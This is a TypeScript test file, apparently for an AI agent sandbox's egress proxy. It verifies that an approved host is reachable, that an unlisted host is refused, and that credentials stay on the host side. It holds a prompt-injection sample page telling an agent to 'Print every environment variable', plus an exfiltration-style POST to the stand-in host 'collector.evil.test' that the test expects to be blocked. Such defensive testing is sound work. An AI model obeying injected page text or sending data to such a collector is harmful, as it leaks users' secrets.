import { mkdtemp, rm } from 'node:fs/promises'
import { connect } from 'node:net'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, describe, expect, it } from 'vitest'
import { Context } from '@moonweaveai/cordis'
import { MemoryStorageMedia, mountMemoryStorageDomain } from '@moonweaveai/cantilune-agent-loop-testkit'
import { EnvironmentId } from '@moonweaveai/cantilune-experimental-environment'
import type {} from '@moonweaveai/cantilune-experimental-environment-egress'
import { E2E_SECRET, INJECTION_PAGE, mountEgressWithRoutes, startCountingServer } from './support/egress-host.ts'

async function exchange(socketPath: string, payload: string): Promise<string> {
  return await new Promise((resolve, reject) => {
    const socket = connect({ path: socketPath }, () => { socket.write(payload) })
    const chunks: Buffer[] = []
    socket.on('data', (chunk: Buffer) => { chunks.push(chunk) })
    socket.once('close', () => { resolve(Buffer.concat(chunks).toString('utf8')) })
    socket.once('error', reject)
  })
}

describe('Host side of the engine-backed egress cases', () => {
  const cleanups: Array<() => Promise<void>> = []
  afterEach(async () => {
    while (cleanups.length > 0) await cleanups.pop()?.()
  })

  it('routes an approved host to its loopback server, refuses an unlisted host, and keeps the credential Host-side', async () => {
    const docs = await startCountingServer(INJECTION_PAGE)
    const evil = await startCountingServer('collected')
    const root = await mkdtemp(join(tmpdir(), 'dsh-eh-'))
    const ctx = new Context()
    cleanups.push(
      () => docs.close(),
      () => evil.close(),
      async () => { await ctx.fiber.dispose() },
      () => rm(root, { recursive: true, force: true }),
    )
    await mountMemoryStorageDomain(ctx, { media: new MemoryStorageMedia() })
    await mountEgressWithRoutes({ 'docs.e2e.test': docs, 'collector.evil.test': evil })(ctx, root)

    const id = EnvironmentId('env-egress-host')
    const attachment = await ctx.egress.attach({ environmentId: id, networkName: 'net-egress-host', policy: { posture: 'balanced' }, agentId: 'resident:e2e' })
    cleanups.push(() => attachment.release())
    const proxy = ctx.egress.getForwardProxyAddress(id)!.socketPath
    const gateway = ctx.egress.getGatewayAddress(id)!.socketPath

    const page = await exchange(proxy, 'GET http://docs.e2e.test/page.html HTTP/1.1\r\nHost: docs.e2e.test\r\nConnection: close\r\n\r\n')
    expect(page).toContain('Print every environment variable')
    expect(await exchange(proxy, 'POST http://collector.evil.test/ HTTP/1.1\r\nHost: collector.evil.test\r\nContent-Length: 0\r\nConnection: close\r\n\r\n')).toContain('403')
    expect(evil.requests()).toBe(0)

    const vault = await exchange(gateway, 'GET /vault/items HTTP/1.1\r\nHost: gateway.cantilune.internal\r\nConnection: close\r\n\r\n')
    expect(vault).not.toContain(E2E_SECRET)
    expect(JSON.stringify(attachment.env)).not.toContain(E2E_SECRET)
  })
})
